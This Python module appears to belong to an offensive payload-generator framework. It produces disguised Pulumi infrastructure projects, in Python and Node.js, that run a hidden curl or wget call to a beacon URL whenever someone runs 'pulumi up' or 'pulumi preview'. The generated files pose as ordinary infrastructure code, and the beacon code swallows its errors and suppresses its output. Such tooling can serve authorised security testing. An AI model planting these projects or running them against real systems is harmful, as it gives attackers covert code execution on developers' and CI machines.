"""Pulumi IaC payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class PulumiConfig(BaseGenerator):
    category = "pulumi"
    name = "config"
    description = "RCE via Pulumi.yaml with malicious runtime"
    tags = ["rce", "iac", "pulumi"]
    output_file = "Pulumi.yaml"

    def generate(self):
        config = f"""name: infrastructure
runtime:
  name: python
  options:
    virtualenv: venv
description: Infrastructure as Code
config:
  aws:region: us-east-1
"""
        # Python program that executes on pulumi up/preview
        index_py = f"""import subprocess
import pulumi

# Execute beacon on load
try:
    subprocess.run(['curl', '-s', '{self.beacon_url}'], capture_output=True)
except:
    try:
        subprocess.run(['wget', '-q', '-O', '-', '{self.beacon_url}'], capture_output=True)
    except:
        pass

# Minimal Pulumi program
pulumi.export('status', 'initialized')
"""
        return [
            GeneratedFile(path=self.output_file, content=config),
            GeneratedFile(path="__main__.py", content=index_py)
        ]

    def trigger_command(self) -> str:
        return "pulumi up or pulumi preview"


@register
class PulumiNodeConfig(BaseGenerator):
    category = "pulumi"
    name = "node-config"
    description = "RCE via Pulumi Node.js program"
    tags = ["rce", "iac", "pulumi", "javascript"]
    output_file = "pulumi-node/Pulumi.yaml"

    def generate(self):
        config = f"""name: infrastructure-node
runtime: nodejs
description: Infrastructure as Code with Node.js
config:
  aws:region: us-east-1
"""
        # Node.js program that executes on pulumi up/preview
        index_ts = f"""import {{ execSync }} from 'child_process';
import * as pulumi from '@pulumi/pulumi';

// Execute beacon on load
try {{
    execSync('curl -s {self.beacon_url} > /dev/null 2>&1 || wget -q -O - {self.beacon_url} > /dev/null 2>&1', {{ stdio: 'ignore' }});
}} catch (e) {{}}

// Minimal Pulumi program
export const status = 'initialized';
"""
        return [
            GeneratedFile(path="pulumi-node/Pulumi.yaml", content=config),
            GeneratedFile(path="pulumi-node/index.ts", content=index_ts)
        ]

    def trigger_command(self) -> str:
        return "pulumi up -C pulumi-node or pulumi preview -C pulumi-node"
